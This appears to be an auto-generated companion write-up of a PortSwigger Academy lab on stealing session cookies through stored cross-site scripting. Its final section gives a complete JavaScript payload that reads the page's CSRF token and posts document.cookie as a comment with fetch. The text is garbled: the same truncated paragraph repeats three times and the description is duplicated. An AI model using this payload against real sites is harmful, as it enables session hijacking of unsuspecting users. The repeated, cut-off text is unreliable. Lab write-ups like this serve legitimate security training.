# Exploiting cross-site scripting to steal cookies

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-329BF48C22BF6A30`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/Cross-Site-Scripting/XSS-14/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Cross-Site-Scripting/XSS-14/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Exploiting cross-site scripting to steal cookies! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Exploiting cross-site scripting to steal cookies! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★☆☆☆☆☆

## Objective

Reproduce the documented solution for Exploiting cross-site scripting to steal cookies and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Exploitation (command 2)
- Exploitation (command 3)

## Phases

### exploitation: Exploitation

Home page: In the home page, we can view one of those posts: And we can leave some comments. Let's try a simple XSS payload: It indeed triggered! Now, let's try to inject JavaScript code that will automaticatly send a POST request to leave a comment, with the session cookie! However, in order to steal user's session cookie, we need: Find the CSRF value: To do so, I'll find all tag that is the CSRF token: The first is the CSRF token. Then, we need to extract it's value: Got it! Construct the fina

```js
document.getElementsByTagName('input')
```

### exploitation: Exploitation (command 2)

Home page: In the home page, we can view one of those posts: And we can leave some comments. Let's try a simple XSS payload: It indeed triggered! Now, let's try to inject JavaScript code that will automaticatly send a POST request to leave a comment, with the session cookie! However, in order to steal user's session cookie, we need: Find the CSRF value: To do so, I'll find all tag that is the CSRF token: The first is the CSRF token. Then, we need to extract it's value: Got it! Construct the fina

```js
document.getElementsByTagName('input')[0].value
```

### exploitation: Exploitation (command 3)

Home page: In the home page, we can view one of those posts: And we can leave some comments. Let's try a simple XSS payload: It indeed triggered! Now, let's try to inject JavaScript code that will automaticatly send a POST request to leave a comment, with the session cookie! However, in order to steal user's session cookie, we need: Find the CSRF value: To do so, I'll find all tag that is the CSRF token: The first is the CSRF token. Then, we need to extract it's value: Got it! Construct the fina

Documented artifact:

    // Wait the window is fully loaded, otherwise the CSRF token will be empty
    window.onload = function (){
        // Fetch CSRF token value
        var csrfToken = document.getElementsByTagName('input')[0].value;

        // Construct the require POST parameters
        var data = 'csrf=' + csrfToken + '&';
        data += 'postId=8&';
        data += 'comment=' + document.cookie + '&';
        data += 'name=XSS&';
        data += 'email=xss@xss.com&';
        data += 'website='

        // Send the victim's cookie
        fetch('https://0ae1002c03c1e617c057f97200fa00c7.web-security-academy.net/post/comment',
            {
                method: 'POST',
                mode: 'no-cors',
                body: data
            }
        )
    };

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/Cross-Site-Scripting/XSS-14/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Cross-Site-Scripting/XSS-14/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
